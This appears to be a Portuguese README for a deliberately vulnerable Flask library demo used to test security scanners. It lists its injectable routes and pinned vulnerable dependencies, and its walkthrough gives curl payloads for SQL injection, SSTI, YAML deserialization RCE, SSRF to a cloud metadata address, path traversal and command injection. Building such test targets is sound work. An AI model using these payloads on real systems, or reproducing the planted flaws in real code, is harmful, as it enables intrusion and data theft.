# BiblioNimbus — Sistema de Biblioteca (Flask)

Aplicação de demonstração para testes de segurança (SAST/SCA/DAST). Catálogo e
empréstimos de uma biblioteca fictícia. **Contém vulnerabilidades propositais.
Não use em produção.**

- **Stack:** Python 3 / Flask + SQLite
- **Porta:** 7003

## Como rodar

```bash
cd python-library
python -m venv .venv
# Windows
.venv\Scripts\python -m pip install flask pyyaml requests
.venv\Scripts\python app.py
```

Acesse http://localhost:7003

### Sobre as dependências (importante para o SCA)

O arquivo [`requirements.txt`](requirements.txt) fixa versões **propositalmente
vulneráveis** (Flask 1.1.1, Jinja2 2.10, PyYAML 5.1, requests 2.19.1) — é o
manifesto que o SCA analisa. Essas versões **não instalam no Python 3.13**
(conflito de resolução), então para *executar* o app neste ambiente use as versões
atuais mostradas acima. As vulnerabilidades de **código** (SAST/DAST) independem da
versão instalada; as de **dependência** (SCA) são lidas do `requirements.txt`.
Para reproduzir as deps antigas de fato, use Python 3.8.

## Credenciais demo

| usuário | senha    | papel |
|---------|----------|-------|
| demo    | demo123  | user  |
| admin   | admin123 | admin |

## Rotas principais

- `GET  /`                — início
- `POST /login`           — login (SQLi)
- `GET  /search?q=`       — busca de livros (SQLi)
- `GET  /greet?name=`     — saudação (SSTI + XSS)
- `GET  /loan/<id>`       — detalhe do empréstimo (IDOR)
- `POST /import/yaml`     — importar YAML (desserialização insegura)
- `POST /import/pickle`   — importar pickle (desserialização/RCE)
- `GET  /fetch?url=`      — proxy de URL (SSRF)
- `GET  /cover?file=`     — capa do livro (path traversal)
- `GET  /convert?fmt=`    — conversão (command injection)

## Walkthrough de ataques

```bash
# SSTI — retorna 49
curl "http://localhost:7003/greet?name={{7*7}}"

# SQL Injection — bypass de login
curl -X POST http://localhost:7003/login --data "username=admin' -- &password=x"

# IDOR — empréstimo de outro usuário
curl http://localhost:7003/loan/2

# Desserialização YAML (RCE via !!python/object/apply)
curl -X POST http://localhost:7003/import/yaml \
  --data-binary '!!python/object/apply:os.system ["id"]'

# SSRF
curl "http://localhost:7003/fetch?url=http://169.254.169.254/latest/meta-data/"

# Path traversal (Windows)
curl "http://localhost:7003/cover?file=..\\..\\..\\..\\Windows\\win.ini"

# Command injection
curl "http://localhost:7003/convert?fmt=txt;whoami"
```

Detalhes em [VULN_NOTES.md](VULN_NOTES.md).
